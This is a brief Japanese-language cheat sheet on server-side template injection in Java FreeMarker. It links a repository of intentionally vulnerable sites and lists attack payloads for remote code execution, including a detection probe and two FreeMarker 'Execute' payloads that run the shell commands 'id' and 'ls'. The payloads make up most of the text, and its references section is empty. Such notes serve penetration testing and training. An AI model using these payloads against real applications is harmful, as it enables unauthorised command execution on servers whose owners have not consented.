# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（Java Freemarker)

- https://github.com/DiogoMRSilva/websitesVulnerableToSSTI/tree/master/java/FreeMarker

## 攻撃する方法 RCE

`${7*7}`

`${"freemarker.template.utility.Execute"?new()("id")}`

`<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("ls") }`


## 参考
